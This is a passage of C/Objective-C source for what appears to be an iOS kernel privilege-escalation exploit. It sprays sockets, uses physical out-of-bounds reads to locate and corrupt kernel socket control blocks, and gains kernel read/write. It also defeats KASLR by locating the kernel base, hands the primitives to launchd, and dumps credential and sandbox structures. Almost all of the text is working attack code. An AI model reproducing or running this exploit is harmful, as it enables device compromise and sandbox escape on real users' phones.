            pe_log("failed to corrupt control_socket at idx: 0x%llx", (uint64_t)control_socket_idx);
        }
    }
    return -1;
}

static void krw_sockets_leak_forever(void) {
    pe_log("krw leak: control_socket_pcb=0x%llx rw_socket_pcb=0x%llx", control_socket_pcb, rw_socket_pcb);

    uint64_t control_socket_addr = early_kread64(control_socket_pcb + off_inpcb_inp_socket);
    uint64_t rw_socket_addr      = early_kread64(rw_socket_pcb + off_inpcb_inp_socket);
    pe_log("krw leak: control_socket_addr=0x%llx rw_socket_addr=0x%llx", control_socket_addr, rw_socket_addr);
    if (!control_socket_addr || !rw_socket_addr) {
        pe_log("couldn't find control_socket_addr || rw_socket_addr");
        return;
    }
    uint64_t control_socket_so_count = early_kread64(control_socket_addr + off_socket_so_usecount);
    uint64_t rw_socket_so_count      = early_kread64(rw_socket_addr + off_socket_so_usecount);
    pe_log("krw leak: control_socket_so_count=0x%llx rw_socket_so_count=0x%llx", control_socket_so_count, rw_socket_so_count);
    early_kwrite64(control_socket_addr + off_socket_so_usecount,
                   control_socket_so_count + 0x0000100100001001ULL);
    early_kwrite64(rw_socket_addr + off_socket_so_usecount,
                   rw_socket_so_count + 0x0000100100001001ULL);

    early_kwrite64(rw_socket_pcb + off_inpcb_inp_depend6_inp6_icmp6filt + 8, 0);
}

static int get_darwin_major_version(void) {
    char osrelease[64] = {0};
    size_t len = sizeof(osrelease);
    if (sysctlbyname("kern.osrelease", osrelease, &len, NULL, 0) != 0) {
        return 0;
    }
    return atoi(osrelease);
}

static void pe_init(void) {
    init_target_file();

    initprocmarkers();
    pe_log("executable_name: %s", executable_name ?: "(unknown)");

    uint8_t *free_thread_arg = calloc(1, PAGE_SZ);
    pe_log("free_thread_arg: %p", free_thread_arg);

    free_thread_start_ptr         = (volatile uint64_t *)(free_thread_arg + 0x00);
    free_target_sync_ptr          = (volatile uint64_t *)(free_thread_arg + 0x08);
    free_target_size_sync_ptr     = (volatile uint64_t *)(free_thread_arg + 0x10);
    target_object_sync_ptr        = (volatile uint64_t *)(free_thread_arg + 0x18);
    target_object_offset_sync_ptr = (volatile uint64_t *)(free_thread_arg + 0x20);
    go_sync_ptr                   = (volatile uint64_t *)(free_thread_arg + 0x28);
    race_sync_ptr                 = (volatile uint64_t *)(free_thread_arg + 0x30);

    pthread_create(&free_thread_jsthread, NULL, free_thread, free_thread_arg);
}

static void pe_v1(void) {
    uint64_t n_of_total_search_mapping_pages = 0x1000ULL * 0x10;
    if (is_a18_devices) n_of_total_search_mapping_pages = 0x10ULL * 0x10;

    uint64_t search_mapping_size = 0x2000ULL * PAGE_SZ;
    if (is_a18_devices) search_mapping_size = 0x10ULL * PAGE_SZ;

    uint64_t total_search_mapping_size = n_of_total_search_mapping_pages * PAGE_SZ;
    uint64_t n_of_search_mappings = total_search_mapping_size / search_mapping_size;

    void *read_buffer  = calloc(1, oob_size);
    void *write_buffer = calloc(1, oob_size);
    initialize_physical_read_write(n_of_oob_pages * PAGE_SZ);

    mach_vm_address_t wired_mapping = 0;
    uint64_t wired_mapping_size = 1024ULL * 1024 * 1024 * 3;
    if (is_a18_devices) {
        mach_vm_allocate(mach_task_self(), &wired_mapping, wired_mapping_size, VM_FLAGS_ANYWHERE);
        pe_log("wired_mapping: 0x%llx", (uint64_t)wired_mapping);
    }

    while (true) {
        if (is_a18_devices) {
            surface_mlock(wired_mapping, wired_mapping_size);
            for (uint64_t s = 0; s < wired_mapping_size / PAGE_SZ; s++)
                uwrite64(wired_mapping + s * PAGE_SZ, 0);
        }

        mach_vm_address_t *search_mappings = calloc(n_of_search_mappings, sizeof(*search_mappings));
        for (uint64_t s = 0; s < n_of_search_mappings; s++) {
            mach_vm_address_t search_mapping_address = 0;
            kern_return_t kr = mach_vm_allocate(mach_task_self(), &search_mapping_address,
                search_mapping_size, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
            if (kr != KERN_SUCCESS) { pe_log("mach_vm_allocate failed!"); break; }
            for (uint64_t k = 0; k < search_mapping_size; k += PAGE_SZ)
                uwrite64(search_mapping_address + k, random_marker);
            search_mappings[s] = search_mapping_address;
        }

        socket_ports_count = 0;
        uint64_t maxfiles = 3 * 10240ULL;
        uint64_t leeway = 4096 * 2;
        uint64_t total = maxfiles - leeway;
        pe_log("spraying %llu sockets...", total);

        for (uint64_t socket_count = 0; socket_count < total; socket_count++) {
            mach_port_t port = spray_socket();
            if (port == (mach_port_t)-1) {
                pe_log("failed to spray sockets: 0x%llx", socket_ports_count);
                break;
            }
            socket_ports_count++;

            if ((socket_count & 0x3FF) == 0) {
                double p = (double)socket_count / (double)total;
                ds_progresssafe(0.30 + (p * 0.15));
            }
        }

        uint64_t start_pcb_id = socket_pcb_ids[0];
        uint64_t end_pcb_id   = socket_pcb_ids[socket_ports_count - 1];
        pe_log("socket_ports_count: 0x%llx", socket_ports_count);
        pe_log("start_pcb_id: 0x%llx", start_pcb_id);
        pe_log("end_pcb_id: 0x%llx", end_pcb_id);

        bool success = false;
        uint64_t total_mappings = n_of_search_mappings;
        for (uint64_t s = 0; s < n_of_search_mappings; s++) {
            mach_vm_address_t search_mapping_address = search_mappings[s];

            pe_log("looking in search mapping: %llu / %llu",
                   s, n_of_search_mappings);

            memory_object_size_t memory_object_size = search_mapping_size;
            mach_port_t memory_object = MACH_PORT_NULL;

            kern_return_t kr = mach_make_memory_entry_64(
                mach_task_self(),
                &memory_object_size,
                search_mapping_address,
                VM_PROT_DEFAULT,
                &memory_object,
                MACH_PORT_NULL
            );

            if (kr != 0) {
                pe_log("mach_make_memory_entry_64 failed!");
                break;
            }

            surface_mlock(search_mapping_address, search_mapping_size);

            uint64_t seeking_offset = 0;
            uint64_t total_pages =
                (search_mapping_size + PAGE_SZ - 1) / PAGE_SZ;

            while (seeking_offset + pc_size <= search_mapping_size) {
                uint64_t current_page = seeking_offset / PAGE_SZ;
                double global_progress = ((double)s + ((double)current_page / (double)total_pages)) / (double)n_of_search_mappings;
                double total_progress = 0.50 + (global_progress * 0.01);

                if ((current_page & 0xF) == 0) {
                    ds_progresssafe(total_progress);
                }

                kr = physical_oob_read_mo(
                    memory_object,
                    seeking_offset,
                    oob_size,
                    oob_offset,
                    read_buffer
                );

                if (kr == KERN_SUCCESS) {
                    if (find_and_corrupt_socket(
                            memory_object,
                            seeking_offset,
                            read_buffer,
                            write_buffer,
                            false
                        ) == KERN_SUCCESS) {

                        success = true;
                        ds_progresssafe(0.60);

                        break;
                    }
                }

                seeking_offset += PAGE_SZ;
            }

            mach_port_deallocate(mach_task_self(), memory_object);

            if (success) {
                break;
            }
        }

        sockets_release();
        for (uint64_t s = 0; s < n_of_search_mappings; s++)
            mach_vm_deallocate(mach_task_self(), search_mappings[s], search_mapping_size);
        free(search_mappings);

        if (is_a18_devices)
            surface_munlock(wired_mapping, wired_mapping_size);

        if (success) break;
        pe_log("retrying ds...");
    }

    free(read_buffer);
    free(write_buffer);
}

static void pe_a18(void) {
    void *read_buffer  = calloc(1, oob_size);
    void *write_buffer = calloc(1, oob_size);
    initialize_physical_read_write(n_of_oob_pages * PAGE_SZ);

    uint64_t wired_mapping_entry_size = PAGE_SZ;
    uint64_t wired_mapping_entries_total_size = 1024ULL * 1024 * 1024 * 2;
    uint64_t n_of_wired_mapping_entries = wired_mapping_entries_total_size / wired_mapping_entry_size;

    pe_log("allocating wired memory (%llu entries)...", n_of_wired_mapping_entries);
    mach_vm_address_t *wired_mapping_entries_addresses = calloc(n_of_wired_mapping_entries, sizeof(*wired_mapping_entries_addresses));
    uint64_t wired_entries_count = n_of_wired_mapping_entries;

    kern_return_t kr;
    mach_vm_address_t wired_address = 0;

    for (uint64_t i = 0; i < n_of_wired_mapping_entries; i++) {
        if (i == 0) {
            do {
                wired_address = 0;
                kr = mach_vm_allocate(mach_task_self(), &wired_address,
                    wired_mapping_entry_size, VM_FLAGS_ANYWHERE);
            } while (kr != KERN_SUCCESS);
        } else {
            wired_address = wired_mapping_entries_addresses[i - 1];
            do {
                wired_address += wired_mapping_entry_size;
                kr = mach_vm_allocate(mach_task_self(), &wired_address,
                    wired_mapping_entry_size, VM_FLAGS_FIXED);
            } while (kr != KERN_SUCCESS);
        }
        wired_mapping_entries_addresses[i] = wired_address;
        surface_mlock(wired_address, wired_mapping_entry_size);
        uwrite64(wired_address, wired_page_marker);
        uwrite64(wired_address + 8, wired_address);
    }
    pe_log("allocating wired memory done");

    while (true) {
        uint64_t search_mapping_size = 0x800ULL * PAGE_SZ;
        mach_vm_address_t search_mapping_address = 0;
        kr = mach_vm_allocate(mach_task_self(), &search_mapping_address,
            search_mapping_size, VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR);
        if (kr != KERN_SUCCESS) { pe_log("mach_vm_allocate failed!"); break; }

        for (uint64_t k = 0; k < search_mapping_size; k += PAGE_SZ)
            uwrite64(search_mapping_address + k, random_marker);
        surface_mlock(search_mapping_address, search_mapping_size);

        memory_object_size_t memory_object_size = search_mapping_size;
        mach_port_t memory_object = MACH_PORT_NULL;
        kr = mach_make_memory_entry_64(mach_task_self(), &memory_object_size,
            search_mapping_address, VM_PROT_DEFAULT, &memory_object, MACH_PORT_NULL);
        if (kr != 0) { pe_log("mach_make_memory_entry_64 failed!"); break; }

        socket_ports_count = 0;
        uint64_t max_sockets_count = 0x5800;
        uint64_t split_count = 8;
        mach_vm_address_t wired_pages[4096];
        uint64_t wired_pages_count = 0;
        bool success = false;
        uint64_t seeking_offset = 0;

        while (seeking_offset < search_mapping_size) {
            kr = physical_oob_read_mo(memory_object, seeking_offset, oob_size, oob_offset, read_buffer);
            if (kr != KERN_SUCCESS) { seeking_offset += PAGE_SZ; continue; }

            if (*(uint64_t *)read_buffer == wired_page_marker) {
                uint64_t wired_page = *(uint64_t *)((uint8_t *)read_buffer + 8);
                pe_log("seeking_offset: 0x%llx: found wired_page: 0x%llx", seeking_offset, wired_page);

                bool dup = false;
                for (uint64_t w = 0; w < wired_pages_count; w++)
                    if (wired_pages[w] == wired_page) { dup = true; break; }
                if (dup) { pe_log("found old wired page!"); seeking_offset += PAGE_SZ; continue; }
                wired_pages[wired_pages_count++] = wired_page;

                for (uint64_t j = 0; j < wired_entries_count; j++) {
                    if (wired_mapping_entries_addresses[j] == wired_page) {
                        wired_mapping_entries_addresses[j] = wired_mapping_entries_addresses[--wired_entries_count];
                        break;
                    }
                }
                uwrite64(wired_page, 0);
                uwrite64(wired_page + 8, 0);

                kr = mach_vm_deallocate(mach_task_self(), wired_page, wired_mapping_entry_size);
                if (kr != KERN_SUCCESS) pe_log("failed to deallocate wired page!");

                uint64_t total = max_sockets_count / split_count;

                for (uint64_t socket_count = 0; socket_count < total; socket_count++) {
                    mach_port_t port = spray_socket();
                    if (port == (mach_port_t)-1) {
                        pe_log("failed to spray sockets: 0x%llx", socket_ports_count);
                        break;
                    }

                    socket_ports_count++;

                    if ((socket_count & 0x3FF) == 0) {
                        double p = (double)socket_count / (double)total;
                        ds_progresssafe(0.30 + (p * 0.40));
                    }
                }

                if (find_and_corrupt_socket(memory_object, seeking_offset,
                    read_buffer, write_buffer, true) == KERN_SUCCESS) {
                    pe_log("seeking_offset: 0x%llx: reallocated PCB page", seeking_offset);
                    success = true;
                    break;
                } else {
                    if (socket_ports_count >= max_sockets_count) {
                        sockets_release();
                        pe_log("waiting for zone trimming...");
                        sleep(20);
                    }
                    seeking_offset = 0;
                }
            } else if (find_and_corrupt_socket(memory_object, seeking_offset,
                        read_buffer, write_buffer, false) == KERN_SUCCESS) {
                pe_log("seeking_offset: 0x%llx: found PCB page", seeking_offset);
                success = true;
                break;
            } else {
                seeking_offset += PAGE_SZ;
            }
        }

        mach_port_deallocate(mach_task_self(), memory_object);
        sockets_release();
        mach_vm_deallocate(mach_task_self(), search_mapping_address, search_mapping_size);
        if (success) break;
        pe_log("retrying ds (a18 path)");
    }

    for (uint64_t i = 0; i < wired_entries_count; i++)
        mach_vm_deallocate(mach_task_self(), wired_mapping_entries_addresses[i], wired_mapping_entry_size);
    free(wired_mapping_entries_addresses);
    free(read_buffer);
    free(write_buffer);
}

static int pe(void) {
    if (stashkrw()) {
        pe_log("recovering primitives from launchd...");
        if (recover_krw_primitives()) {
            g_ds_ready = true;
            pe_log("kernel r/w is ready!");
            ds_progresssafe(0.99);
            
            our_proc = procbypid(getpid());
            our_task = taskbyproc(our_proc);
            
            pe_log("our_proc: 0x%llx", our_proc);
            pe_log("our_task: 0x%llx", our_task);
            return 0;
        }
    }
    
    ds_progresssafe(0.10);
    struct utsname utsname;
    uname(&utsname);
    char *device_machine = utsname.machine;
    pe_log("device: %s", device_machine);
    pe_log("ispac: %s", is_pac_supported() ? "yes" : "no");

    pe_init();
    ds_progresssafe(0.30);
    pe_v1();
    ds_progresssafe(0.70);

    pe_log("highest_success_idx: %llu", highest_success_idx);
    pe_log("success_read_count: %llu", success_read_count);

    uwrite64((uint64_t)go_sync_ptr, 0);
    uwrite64((uint64_t)race_sync_ptr, 1);
    pthread_join(free_thread_jsthread, NULL);

    close(write_fd);
    close(read_fd);

    ds_progresssafe(0.80);
    pe_log("walking kernel structures...");

    control_socket_pcb = early_kread64(rw_socket_pcb + off_inpcb_inp_list_le_next);
    pe_log("control_socket_pcb: 0x%llx", control_socket_pcb);

    uint64_t text_ptr = 0;
    if (get_darwin_major_version() >= 23) {
        uint64_t pcbinfo_pointer = early_kread64(control_socket_pcb + off_inpcb_inp_pcbinfo);
        uint64_t ipi_zone = early_kread64(pcbinfo_pointer + off_inpcbinfo_ipi_zone);
        text_ptr = early_kread64(ipi_zone + off_kalloc_type_view_kt_zv_zv_name);

        pe_log("pcbinfo_pointer: 0x%llx", pcbinfo_pointer);
        pe_log("ipi_zone: 0x%llx", ipi_zone);
        pe_log("zv_name: 0x%llx", text_ptr);
    } else {
        uint64_t socket_ptr = early_kread64(control_socket_pcb + off_inpcb_inp_socket);
        uint64_t proto_ptr = early_kread64(socket_ptr + off_socket_so_proto);
        uint64_t raw_text_ptr = early_kread64(proto_ptr + off_protosw_pr_input);
        text_ptr = xpaci(raw_text_ptr);

        pe_log("socket_ptr: 0x%llx", socket_ptr);
        pe_log("proto_ptr: 0x%llx", proto_ptr);
        pe_log("raw_text_ptr: 0x%llx", raw_text_ptr);
        pe_log("text_ptr: 0x%llx", text_ptr);
    }

    kernel_base = text_ptr & 0xFFFFFFFFFFFFC000ULL;
    pe_log("searching for kernel mach-o header from 0x%llx...", kernel_base);
    int search_iters = 0;
    uint64_t fallback_execute_base = 0;
    while (search_iters < 0x10000) {
        uint64_t magic = early_kread64(kernel_base);
        if (magic == 0x100000cfeedfacfULL) {
            uint64_t cpuinfo = early_kread64(kernel_base + 8);
            uint32_t file_type = (uint32_t)(cpuinfo >> 32);
            pe_log("candidate mach-o at 0x%llx: filetype=%u cpuinfo=0x%llx (iter=%d)", kernel_base, file_type, cpuinfo, search_iters);
            if (file_type == 0xC) {
                pe_log("found mh_fileset header at 0x%llx", kernel_base);
                break;
            }
            if (file_type == 0x2 && fallback_execute_base == 0) {
                fallback_execute_base = kernel_base;
            }
        }
        kernel_base -= PAGE_SZ;
        search_iters++;
    }
    if (search_iters >= 0x10000) {
        if (fallback_execute_base != 0) {
            kernel_base = fallback_execute_base;
            pe_log("no mh_fileset found, falling back to mh_execute at 0x%llx", kernel_base);
        } else {
            pe_log("kernel base search exhausted after %d iterations!", search_iters);
            return -1;
        }
    }
    
    {
        uint64_t pstatic = gProfileExtra.static_kernel_base;
        uint64_t pfileset = pstatic ? (pstatic - 0x8000ULL) : 0;
        if (!pfileset) return -1;
        kernel_slide = kernel_base - pfileset;
    }
    
    uint64_t a = kernel_base;
    uint64_t b = our_task;
    uint64_t c = our_proc;

    uint64_t addrs[3] = { a, b, c };

    uint64_t highest = 0;

    for (int i = 0; i < 3; i++) {
        uint64_t v = addrs[i];

        for (int bit = 63; bit >= 0; bit--) {
            if (v & (1ULL << bit)) {
                if (bit > highest)
                    highest = bit;
                break;
            }
        }
    }

    uint64_t va_bits = highest + 1;

    if ((a >> va_bits) != 0)
        va_bits++;

    uint64_t t1sz_boot = 64 - va_bits;

    pe_log("t1sz_boot: 0x%llx", t1sz_boot);
    pe_log("kernel_base:  0x%llx", kernel_base);
    pe_log("kernel_slide: 0x%llx", kernel_slide);
    ds_progresssafe(0.99);
    krw_sockets_leak_forever();

    g_ds_ready = true;
    pe_log("kernel r/w is ready!");
    ds_progresssafe(0.99);
    
    our_proc = proc_self();
    if (!our_proc) {
        pe_log("our_proc lookup failed");
        return 0;
    }
    our_task = task_self();
    if (!our_task) {
        pe_log("our_task lookup failed");
        return 0;
    }
    
    pe_log("our_proc: 0x%llx", our_proc);
    pe_log("our_task: 0x%llx", our_task);
    if (stashkrw()) {
        pe_log("transferring primitives to launchd...");
        if (transfer_krw_to_launchd()) {
            pe_log("transferred primitives to launchd");
        } else {
            pe_log("failed to transfer primitives to launchd");
        }
    }
    return 0;
}

void ds_request_cancel(void) {
    krw_request_cancel();
}

void ds_fini(void) {
    g_ds_ready = false;
    krw_fini();
}

int ds_run(void) {
    g_ds_ready = false;
    krw_clear_cancel();
    g_max_progress = 0.0;
    ds_progresssafe(0.0);
    if (!lara_profile_ready()) {
        ds_status("Unsupported device or iOS build: no signed profile available");
        pe_log("blocked: no valid signed profile for this device/build (fail-closed)");
        ds_progresssafe(1.0);
        return -2;
    }
    ds_status("Starting exploit");
    pe_log("starting libkrw port (data-only KRW; kcall/RemoteCall disabled)");
    krw_set_progress_callback(ds_krw_progress);
    BOOL smartioMode = [[[NSProcessInfo processInfo] arguments] containsObject:@"-smartio"];
    BOOL quietProbe = [[[NSProcessInfo processInfo] arguments] containsObject:@"-rcprobe"]
                   || [[[NSProcessInfo processInfo] arguments] containsObject:@"-rctest"]
                   || [[[NSProcessInfo processInfo] arguments] containsObject:@"-rcdump2"]
                   || [[[NSProcessInfo processInfo] arguments] containsObject:@"-rcdump3"];
    krw_set_verbose((smartioMode || quietProbe) ? 0 : 1);
    krw_set_auto_unload(1);
    int result = -1;
    const int maxAttempts = 3;
    for (int attempt = 1; attempt <= maxAttempts; attempt++) {
        if (krw_cancel_requested()) { result = -99; break; }
        if (attempt > 1) {
            useconds_t backoff = (useconds_t)(1000000 + (attempt - 2) * 1000000);
            pe_log("libkrw init retry %d/%d (backoff %u ms)", attempt, maxAttempts, (unsigned)(backoff/1000));
            ds_status("Retrying exploit initialization");
            krw_fini();
            useconds_t slept = 0;
            while (slept < backoff && !krw_cancel_requested()) {
                useconds_t step = backoff - slept; if (step > 100000) step = 100000;
                usleep(step); slept += step;
            }
            if (krw_cancel_requested()) { result = -99; break; }
        }
        result = krw_init();
        if (result == 0) break;
        if (result == -99) break;
        pe_log("libkrw krw_init failed: %d (attempt %d/%d)", result, attempt, maxAttempts);
        if (result == -12 || result == -13 || result == -14 || result == -15 || result == -2 || result == -3 || result == -6) break;
    }
    if (result == 0 && krw_cancel_requested()) {
        pe_log("libkrw init cancelled by lifecycle teardown");
        krw_fini();
        result = -99;
    }
    if (result != 0) {
        if (result == -99) ds_status("Cancelled");
        else if (result == -13) ds_status("No KASLR leak trigger on this iOS build — seed/cache required");
        else if (result == -14) ds_status("MTE hardware: socket carrier required (ANE fallback refused) — see log");
        else if (result == -15) ds_status("Profile/template invariant validation failed — see log");
        else if (result == -12) ds_status("Leak trigger unavailable — see log");
        else if (result == -7) ds_status("Slide pin failed — see log");
        else ds_status("Exploit initialization failed — see log");
        ds_progresssafe(0.99);
        return result;
    }
    const krw_ctx_t *ctx = krw_ctx();
    kernel_base = ctx->kernel_base;
    kernel_slide = ctx->slide;
    our_proc = ctx->proc;
    our_task = ctx->task;
    control_socket = -1;
    rw_socket = -1;
    control_socket_pcb = 0;
    rw_socket_pcb = 0;
    g_ds_ready = true;
    pe_log("libkrw ready: slide=0x%llx kbase=0x%llx C=0x%llx proc=0x%llx task=0x%llx",
           kernel_slide, kernel_base, ctx->C, our_proc, our_task);
    pe_log("libkrw ctx: proc_ro=0x%llx ucred=0x%llx vm_map=0x%llx pmap=0x%llx",
           ctx->proc_ro, ctx->ucred, ctx->vm_map, ctx->pmap);
    pe_log("libkrw ane cap: D=0x%llx max=0x%x mode=%d loads=%d",
           ctx->ane_D, ctx->ane_max, ctx->cap_mode, krw_load_count());
    ds_progresssafe(0.95);
    ds_status("Running kernel R/W self-test");
    if (!smartioMode) {
        int st = krw_selftest();
        pe_log("libkrw selftest rc=%d", st);
    }
    ds_progresssafe(0.99);
    ds_status("Kernel R/W ready");
    return 0;
}


static bool dump_is_kptr(uint64_t v) {
    return krw_is_kptr(v);
}

static void dump_ascii(FILE *fp, const char *label, uint64_t addr) {
    if (!dump_is_kptr(addr)) { fprintf(fp, "%s @0x%llx: not-ptr\n", label, (unsigned long long)addr); return; }
    uint8_t buf[48]; memset(buf,0,sizeof(buf));
    for (int i=0;i<32;i+=8) { uint64_t v=0; if (kread64(addr+(uint64_t)i,&v)!=0) { fprintf(fp,"%s @0x%llx: kread-fail\n",label,(unsigned long long)addr); return; } memcpy(buf+i,&v,8); }
    buf[31]=0;
    for (int i=0;i<31;i++) if (buf[i] < 0x20 || buf[i] > 0x7e) { buf[i]=0; break; }
    fprintf(fp, "%s @0x%llx: '%s'\n", label, (unsigned long long)addr, (char*)buf);
}

static void dump_qwords(FILE *fp, const char *label, uint64_t addr, size_t len) {
    fprintf(fp, "==== %s @0x%llx len=0x%zx\n", label, (unsigned long long)addr, len);
    for (size_t off=0; off<len; off+=8) {
        uint64_t v=0;
        if (kread64(addr+off,&v)!=0) { fprintf(fp,"  +0x%04zx: kread-fail\n", off); continue; }
        fprintf(fp,"  +0x%04zx: 0x%016llx", off, (unsigned long long)v);
        if (dump_is_kptr(v)) fprintf(fp,"  <kptr>");
        fprintf(fp,"\n");
    }
}

void ds_dump_state(void) {
    const krw_ctx_t *ctx = krw_ctx();
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) return;
    char path[PATH_MAX];
    snprintf(path,sizeof(path),"%s/krw_dump.txt",[docs.firstObject UTF8String]);
    FILE *fp=fopen(path,"w");
    if (!fp) return;
    fprintf(fp,"proc=0x%llx task=0x%llx proc_ro=0x%llx ucred=0x%llx vm_map=0x%llx pmap=0x%llx kbase=0x%llx slide=0x%llx\n",
            (unsigned long long)ctx->proc,(unsigned long long)ctx->task,(unsigned long long)ctx->proc_ro,
            (unsigned long long)ctx->ucred,(unsigned long long)ctx->vm_map,(unsigned long long)ctx->pmap,
            (unsigned long long)ctx->kernel_base,(unsigned long long)ctx->slide);
    NSUserDefaults *def=[NSUserDefaults standardUserDefaults];
    uint64_t rootoff=[[def objectForKey:@"lara.rootvnodeoff"] unsignedLongLongValue];
    fprintf(fp,"rootoff=0x%llx\n",(unsigned long long)rootoff);

    dump_qwords(fp,"proc_0x400",ctx->proc+0x400,0x368);
    dump_qwords(fp,"proc_ro",ctx->proc_ro,0x100);
    dump_qwords(fp,"ucred",ctx->ucred,0x90);
    dump_qwords(fp,"vm_map",ctx->vm_map,0x100);

    {
        void *m = mmap(NULL, 0x4000, PROT_READ, MAP_PRIVATE|MAP_ANON, -1, 0);
        uint64_t target = (m==MAP_FAILED)?0:(uint64_t)m;
        fprintf(fp,"==== vm_map test mmap=0x%llx\n",(unsigned long long)target);
        uint64_t header = ctx->vm_map + 0x10;
        uint64_t first=0; uint32_t nent=0;
        kread64(header+0x8,&first); kread32(header+0x20,&nent);
        fprintf(fp,"vm_map+0x10 header=0x%llx first=0x%llx nent=0x%x\n",(unsigned long long)header,(unsigned long long)first,nent);
        uint64_t e=first;
        for (int i=0;i<4096 && dump_is_kptr(e);i++) {
            uint64_t start=0,end=0; kread64(e+0x10,&start); kread64(e+0x18,&end);
            if (target && target>=start && target<end) {
                fprintf(fp,"FOUND entry %d @0x%llx start=0x%llx end=0x%llx\n",i,(unsigned long long)e,(unsigned long long)start,(unsigned long long)end);
                dump_qwords(fp,"vmmap_entry_test",e,0x80);
                break;
            }
            uint64_t next=0; kread64(e+0x8,&next); e=next;
        }
        if (m!=MAP_FAILED) munmap(m,0x4000);
    }

    if (rootoff) {
        uint64_t rv=0; uint64_t rv_sym=ctx->kernel_base+rootoff;
        if (kread64(rv_sym,&rv)==0 && dump_is_kptr(rv)) {
            fprintf(fp,"rootvnode_sym=0x%llx rootvnode=0x%llx\n",(unsigned long long)rv_sym,(unsigned long long)rv);
            dump_qwords(fp,"rootvnode",rv,0x200);
            uint64_t nc=0,nm=0,par=0,mnt=0,dat=0,ubc=0;
            kread64(rv+0x30,&nc); kread64(rv+0xb8,&nm); kread64(rv+0xc0,&par); kread64(rv+0xd8,&mnt); kread64(rv+0xe0,&dat); kread64(rv+0x78,&ubc);
            fprintf(fp,"rv+0x30 nc=0x%llx rv+0xb8 name=0x%llx rv+0xc0 parent=0x%llx rv+0xd8 mount=0x%llx rv+0xe0 data=0x%llx rv+0x78 ubc=0x%llx\n",
                    (unsigned long long)nc,(unsigned long long)nm,(unsigned long long)par,(unsigned long long)mnt,(unsigned long long)dat,(unsigned long long)ubc);
            dump_ascii(fp,"rv+0xb8-name",nm);
            if (dump_is_kptr(nc)) {
                dump_qwords(fp,"namecache_first",nc,0x100);
                uint64_t nm2=0,vp2=0; kread64(nc+0x58,&nm2); kread64(nc+0x48,&vp2);
                fprintf(fp,"nc+0x58 nm=0x%llx nc+0x48 vp=0x%llx\n",(unsigned long long)nm2,(unsigned long long)vp2);
                dump_ascii(fp,"nc+0x58-name",nm2);
                if (dump_is_kptr(vp2)) {
                    uint64_t vn=0; kread64(vp2+0xb8,&vn);
                    fprintf(fp,"child vp=0x%llx vp+0xb8 name=0x%llx\n",(unsigned long long)vp2,(unsigned long long)vn);
                    dump_ascii(fp,"child-vp-name",vn);
                }
            }
        } else {
            fprintf(fp,"rootvnode read fail sym=0x%llx\n",(unsigned long long)rv_sym);
        }
    }

    {
        uint64_t label=0,sandbox=0,extset=0;
        kread64(ctx->ucred+0x78,&label);
        fprintf(fp,"ucred+0x78 label=0x%llx\n",(unsigned long long)label);
        if (dump_is_kptr(label)) {
            dump_qwords(fp,"label",label,0x40);
            kread64(label+0x10,&sandbox);
            fprintf(fp,"label+0x10 sandbox=0x%llx\n",(unsigned long long)sandbox);
            if (dump_is_kptr(sandbox)) {
                dump_qwords(fp,"sandbox",sandbox,0x200);
                kread64(sandbox+0x10,&extset);
                fprintf(fp,"sandbox+0x10 extset=0x%llx\n",(unsigned long long)extset);
                if (dump_is_kptr(extset)) {
                    dump_qwords(fp,"sandbox_extset",extset,0x100);
                    int done=0;
                    for (int i=0;i<16 && done<2;i++) {
                        uint64_t hdr=0; kread64(extset+(uint64_t)i*8,&hdr);
                        if (!dump_is_kptr(hdr)) continue;
                        fprintf(fp,"==== ext slot %d hdr=0x%llx\n",i,(unsigned long long)hdr);
                        dump_qwords(fp,"ext_hdr",hdr,0x40);
                        uint64_t ext=0; kread64(hdr+0x8,&ext);
                        fprintf(fp,"hdr+0x8 ext=0x%llx\n",(unsigned long long)ext);
                        if (dump_is_kptr(ext)) {
                            dump_qwords(fp,"ext",ext,0x80);
                            uint64_t da=0,dl=0; kread64(ext+0x40,&da); kread64(ext+0x48,&dl);
                            fprintf(fp,"ext+0x40 data=0x%llx ext+0x48 datalen=0x%llx\n",(unsigned long long)da,(unsigned long long)dl);
                            if (dump_is_kptr(da)) dump_ascii(fp,"ext-data",da);
                        }
                        done++;
                    }
                }
            }
        }
    }
    fclose(fp);
}


static uint64_t sm_pac39(uint64_t raw) {
    return lara_profile_preserve_ptr(raw);
}
static uint64_t sm_dec(uint64_t raw) {
    return lara_profile_preserve_ptr(raw);
}
static int sm_reads = 0;
static uint64_t sm_kr(uint64_t a, const char *label) {
    uint64_t v=0; int r=kread64(a,&v); sm_reads++;
    printf("[smartio] RD %-28s @0x%llx -> 0x%llx%s\n", label, (unsigned long long)a, (unsigned long long)v, r?" FAIL":"");
    fflush(stdout);
    return v;
}
static int sm_isptr(uint64_t v) {
    return krw_is_kptr(v);
}


static void vp_kr(const char *label, uint64_t addr, uint64_t *out) {
    uint64_t v=0; int r=kread64(addr,&v); if (out) *out=v;
    printf("[vfsprobe] %-30s @0x%llx -> 0x%llx%s\n", label, (unsigned long long)addr, (unsigned long long)v, r?" FAIL":"");
    fflush(stdout);
}
static void vp_str(const char *label, uint64_t addr) {
    if (!sm_isptr(addr)) { printf("[vfsprobe] %-30s @0x%llx not-ptr\n", label, (unsigned long long)addr); return; }
    uint8_t buf[40]; memset(buf,0,sizeof(buf));
    if (kread_buf(addr, buf, 32) != 0) { printf("[vfsprobe] %-30s @0x%llx kread-fail\n", label, (unsigned long long)addr); return; }
    for (int i=0;i<31;i++) if (buf[i] < 0x20 || buf[i] > 0x7e) { buf[i]=0; break; }
    printf("[vfsprobe] %-30s @0x%llx = '%s'\n", label, (unsigned long long)addr, (char*)buf);
    fflush(stdout);
}



int ds_test_vfs_listdir(const char *path) {
    vfs_entry_t *ents = NULL; int cnt = 0;
    int r = vfs_listdir(path, &ents, &cnt);
    printf("[vfstest] listdir('%s') r=%d count=%d\n", path, r, cnt);
    if (r == 0 && ents) {
        for (int i = 0; i < cnt && i < 12; i++) printf("[vfstest]   [%d] %s type=%u\n", i, ents[i].name, ents[i].d_type);
        vfs_freelisting(ents);
    }
    fflush(stdout);
    return r == 0 ? cnt : -1;
}


int ds_test_decrypt_synth(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) return -1;
    char inpath[PATH_MAX], outpath[PATH_MAX];
